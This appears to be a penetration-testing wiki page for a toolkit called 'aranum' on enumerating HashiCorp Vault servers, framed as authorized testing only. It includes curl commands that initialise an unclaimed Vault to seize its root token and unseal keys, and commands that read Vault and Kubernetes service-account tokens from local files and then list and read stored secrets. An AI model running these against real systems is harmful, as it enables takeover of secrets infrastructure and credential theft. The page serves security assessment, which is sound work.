---
service: vault
title: HashiCorp Vault
ports: 8200, 8201
aliases: vault
---

# HashiCorp Vault — quick wins

**When you see it:** 8200/tcp open and `/v1/sys/seal-status` returns JSON. JSON alone is not
enough — aranum (and you) should confirm Vault only when the response carries all of
`"sealed":true|false`, numeric `"t":<int>` and `"n":<int>` (Shamir threshold/shares), and an
empty or semver-shaped `"version"` (`1.18.3`, `1.18.3+ent`, `1.18.3+ent.hsm`, `1.15.4-rc1`).
Random keyword-stuffed JSON mimics the shape otherwise. Once confirmed, the unauthenticated
`seal-status`/`health` endpoints leak the exact version and cluster topology, and an
**uninitialized** Vault is a land-grab: the first caller to `POST /v1/sys/init` would own the
root token and unseal keys.

> Authorized testing only. Triage is read-only (GET on `sys/*`). If you find an uninitialized
> Vault during an engagement, **stop, report immediately, and require explicit written
> authorization before any `POST /v1/sys/init`** — the write (marked ✏️) creates root
> credentials and changes state, and the dispatcher's `_hints.txt` says the same.

<!-- v36_25_ref_begin -->

## Dispatcher reference

Per-dispatcher operator reference, mechanically derived from the shipped registry at cut-time. Regenerate with `python3 scripts/_v36_25_wiki_reference.py`.

### Invocation

```sh
OUT=./out ENUM_USER=... ENUM_PASS=... \
  aranumtoolkit/network/enum-vault.sh <ip[:port]>
```

- Dispatcher script: `aranumtoolkit/network/enum-vault.sh` (manual-only: false; opt-in gate required: false).
- Default ports (from wiki frontmatter): `8200, 8201`.
- No `ENUM_*` environment gate variables in the dispatcher source — `OUT` and credential vars (`ENUM_USER`, `ENUM_PASS`, `ENUM_HASH`) are the only inputs.

### Tool chain

The dispatcher invokes the following external tool families (from `aranumtoolkit/network/dispatchers.json`):
- `curl`

### Phase catalog

- **1 / discovery** — Vault API reachability
- **2 / enumeration** — Seal/init state checks

### Risk & scope

- Tags: `secrets`, `infra`.
- Priority base: `830`.
- Next action: Review seal/init state and unauth metadata

### Validation history

Verdicts carried forward from the cumulative sweeps shipped in `aranumtoolkit/network/dispatcher_validation.json` and the two real-network sweep JSONs under `docs/research/`:

- No real-daemon or mock-listener sweep row for this dispatcher in v17–v19 or v5/v6. See `aranumtoolkit/network/dispatcher_validation.json` for the cumulative registry snapshot.

<!-- v36_25_ref_end -->

## Triage (read-only)
```sh
curl -sk https://H:8200/v1/sys/seal-status | python3 -m json.tool   # version, sealed, cluster
curl -sk https://H:8200/v1/sys/health                              # init/sealed/standby flags
curl -sk https://H:8200/v1/sys/init                                # {"initialized":true|false}
curl -sk https://H:8200/v1/sys/leader                              # HA leader / cluster addr
```

## Quick wins

### Version + cluster leak (even when sealed)
```sh
curl -sk https://H:8200/v1/sys/seal-status | python3 -c 'import sys,json;d=json.load(sys.stdin);print(d.get("version"),d.get("cluster_name"),"sealed=",d.get("sealed"))'
```
*Why:* `seal-status` is unauthenticated and returns the exact Vault version and cluster name
even on a fully sealed vault — compare the version string against vendor advisories (e.g.
CVE-2020-16250 / CVE-2020-16251 AWS IAM/AppRole auth bypass, affected Vault 1.5.0–1.5.3 and
1.4.0–1.4.4 and earlier; CVE-2021-27668 policy bypass, affected 1.0.0 and later up to 1.6.4
and 1.7.1) and scope the cluster. aranum reports the raw version string but does **not**
perform CVE matching — the comparison is yours.

### Uninitialized Vault — seize root ✏️
```sh
curl -sk https://H:8200/v1/sys/init            # {"initialized":false} = up for grabs
# initialize and capture root token + unseal keys (WRITES state):
curl -sk -X PUT https://H:8200/v1/sys/init -d '{"secret_shares":1,"secret_threshold":1}'
```
*Why:* an uninitialized Vault has no owner — whoever calls `/v1/sys/init` first receives the
root token and unseal key(s) and controls every secret the vault will ever hold. Rare but
catastrophic; the read-side `init` check tells you if it applies.

### Authenticated enumeration (if you have a token)
```sh
# find a token first
echo "$VAULT_TOKEN"                                                     # env from a shell
cat ~/.vault-token 2>/dev/null                                          # Vault CLI default
cat /var/run/secrets/kubernetes.io/serviceaccount/token 2>/dev/null     # k8s pod JWT

curl -sk -H "X-Vault-Token: TOKEN" https://H:8200/v1/sys/mounts        # secret engines
curl -sk -H "X-Vault-Token: TOKEN" https://H:8200/v1/sys/auth          # auth methods
# list each discovered KV prefix before reading a specific key:
curl -sk -H "X-Vault-Token: TOKEN" "https://H:8200/v1/secret/metadata?list=true"
curl -sk -H "X-Vault-Token: TOKEN" "https://H:8200/v1/secret/data/PATH"
```
*Why:* a token leaked from KV/env/CI/pod volumes unlocks the mounted secret engines — enumerate
each mount with `?list=true` to build the key tree, **then** descend to concrete keys. The
`VAULT_TOKEN` env, `~/.vault-token`, and Kubernetes service-account JWTs are the token sources
aranum's hint file calls out. Tokens are the whole game with Vault.

## aranum helpers
- `aranumtoolkit/network/enum-vault.sh` — dispatcher. For each target:
  1. Try both `http://` and `https://`.
  2. GET `/v1/sys/seal-status`; confirm Vault only when the response contains `"sealed":`,
     numeric `"t"` and `"n"`, and either an empty or semver-shaped `"version"` (to defeat
     keyword-stuffed JSON mimicry — anchored on the v0.22.1 "specifically-crafted evil
     servers" note).
  3. GET `/v1/sys/health` for the init/sealed/standby flags.
  4. Only when Vault is confirmed: GET `/v1/sys/init`. `"initialized":false` raises the
     "claim-init opportunity" HIT. Absence of an init artefact means Vault was not
     confirmed on that scheme, not that initialization is unknown.
  5. Writes `seal_<scheme>_<port>.txt`, `health_<scheme>_<port>.txt`, and (when confirmed)
     `init_<scheme>_<port>.txt`. The capabilities sync block lists `vault` as an external
     tool, but the dispatcher never invokes it — every request is via `curl`.

The Vault dispatcher uses curl against `/v1/sys/health`; curl not installed aborts it with a dependency-skipping line, and when the tool IS present the endpoint responds with the seal status plus an HTTP 2xx alive-verdict in one pass.


## Gotchas
- A **sealed** vault leaks version/topology but won't serve secrets until unsealed with the key shares — note the version and move on.
- No default creds: brute-forcing a root token is infeasible — the real paths are an uninitialized vault, a leaked token, or a version-specific auth CVE.
- 8201 is the cluster/replication port (server-to-server), not for client reads — target 8200.
- Vault fronted by Consul (`wiki/consul.md`) sometimes has tokens/secrets sitting in the Consul KV — check there too.

## Sources
- Vault `sys/seal-status` / `sys/init` API docs; CVE-2020-16250/16251, CVE-2021-27668 advisories; aranum `enum-vault.sh` header notes.

An uninitialised Vault reached from the network is CRITICAL — the dispatcher tags the claim-init opportunity as a high-value, exploitable finding because the first `sys/init` caller takes over root tokens and unseal keys.

<!-- rev10:capabilities:start -->
<!-- synced from enum-vault.sh @ aranum v0.36.26 on 13DEC2026 by scripts/wiki-sync-capabilities.py — DO NOT HAND-EDIT this block -->

## Capabilities (aranum v0.36.26)

### CLI flags

- `--port`
- `--targets`

### External tools used

`curl`, `vault`

<!-- rev10:capabilities:end -->

<!-- v8_validation:begin -->
<!-- generated by scripts/inject-v8-validation-content.py — DO NOT HAND-EDIT this block -->

## v8 real-network validation (aranum v0.36.27)

**Kind:** REAL-DAEMON — the v8 sweep brings up a real upstream daemon on an internal Docker network and runs `enum-vault.sh` against its real IP, exactly as it would run against a live engagement target.

**Image:** `hashicorp/vault:1.15`

**Wire-protocol surface:** hashicorp/vault in dev mode serves the Vault API on 8200/tcp.

**Live run (13DEC2026 UTC):** verdict `LIVE-REAL-FINDING`, dispatcher rc=`0`, duration `0.11s`, container IP `172.22.0.2`.

The dispatcher produced evidence against the real daemon — the enumeration logic exercised the real wire protocol and parsed a real response, not a captured-response substitute.

<!-- v8_validation:end -->

